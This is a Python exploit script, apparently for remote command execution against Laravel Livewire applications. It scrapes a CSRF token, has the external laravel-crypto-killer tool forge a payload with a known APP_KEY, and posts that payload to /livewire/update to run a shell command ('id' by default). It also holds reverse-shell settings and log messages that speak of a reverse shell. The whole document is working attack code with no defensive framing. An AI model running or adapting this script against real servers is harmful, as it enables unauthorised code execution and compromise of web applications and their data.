#!/usr/bin/env python3
"""Send a command via Livewire RCE exploit."""
import requests
import re
import json
import sys
import subprocess

requests.packages.urllib3.disable_warnings()

APP_KEY = "base64:YOUR_APP_KEY_HERE"
TARGET = "https://target.com"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

# Reverse shell configuration
REVERSE_IP = "YOUR_IP"
REVERSE_PORT = "4444"

# Simple test command first
reverse_shell_payload = "id"

# Use reverse shell as command
cmd = reverse_shell_payload
func = sys.argv[1] if len(sys.argv) > 1 else "exec"

s = requests.Session()

# Get CSRF token and snapshot
print(f"[*] Executing reverse shell to {REVERSE_IP}:{REVERSE_PORT}")
r = s.get(TARGET, verify=False, headers={"User-Agent": UA})

# Get CSRF
csrf_m = re.search(r'data-csrf="([^"]+)"', r.text)
csrf_token = csrf_m.group(1)

# Get first snapshot
snapshots = re.findall(r'wire:snapshot="([^"]*)"', r.text)
snap_decoded = snapshots[0].replace("&quot;", '"').replace("&amp;", "&").replace("&#039;", "'")
snap_json = json.loads(snap_decoded)

# Use working template from laravel-crypto-killer
real_request = {
    "_token": csrf_token,
    "components": [{
        "snapshot": "{\"data\": {\"locale\": \"ar\"}, \"memo\": {\"id\": \"uHP0YW5ZI0vrwcPwDla8\", \"name\": \"change-localized\", \"path\": \"/\", \"method\": \"GET\", \"children\": [], \"errors\": [], \"locale\": \"ar\"}, \"checksum\": \"7e4d804db27716c6424ae38db881700ae95aae2179eddb6808e1ec6c21683068\"}",
        "updates": {},
        "calls": [{"path": "", "method": "__call", "params": []}]
    }]
}

with open("laravel-crypto-killer/exploits/request_cmd.json", "w") as f:
    json.dump(real_request, f)

# Generate exploit payload
print(f"[*] Using function: {func}")
print(f"[*] Command payload: {cmd[:100]}...")

result = subprocess.run(
    [sys.executable, "laravel-crypto-killer/laravel_crypto_killer.py", "exploit", "-e", "livewire",
     "-k", APP_KEY, "-j", "laravel-crypto-killer/exploits/request_cmd.json", "-f", func, "-p", cmd],
    capture_output=True, text=True
)

print(f"[*] Crypto killer stdout: {result.stdout}")
print(f"[*] Crypto killer stderr: {result.stderr}")

payload = result.stdout.strip()
print(f"[*] Final payload: {payload[:200]}...")

# Send
r2 = s.post(
    f"{TARGET}/livewire/update",
    data=payload,
    headers={
        "Content-Type": "application/json",
        "X-CSRF-TOKEN": csrf_token,
        "X-Livewire": "true",
        "Accept": "application/json",
        "User-Agent": UA,
        "Referer": TARGET,
        "X-Requested-With": "XMLHttpRequest",
    },
    verify=False,
    timeout=15,
)

# Extract command output (before the JSON error response)
body = r2.text
if "{" in body:
    cmd_output = body[:body.index("{")].strip()
else:
    cmd_output = body.strip()

if cmd_output:
    print(f"\n[+] Command output:\n{cmd_output}")
else:
    print(f"\n[-] No visible output. Status: {r2.status_code}")
    print(f"Response: {body[:500]}")
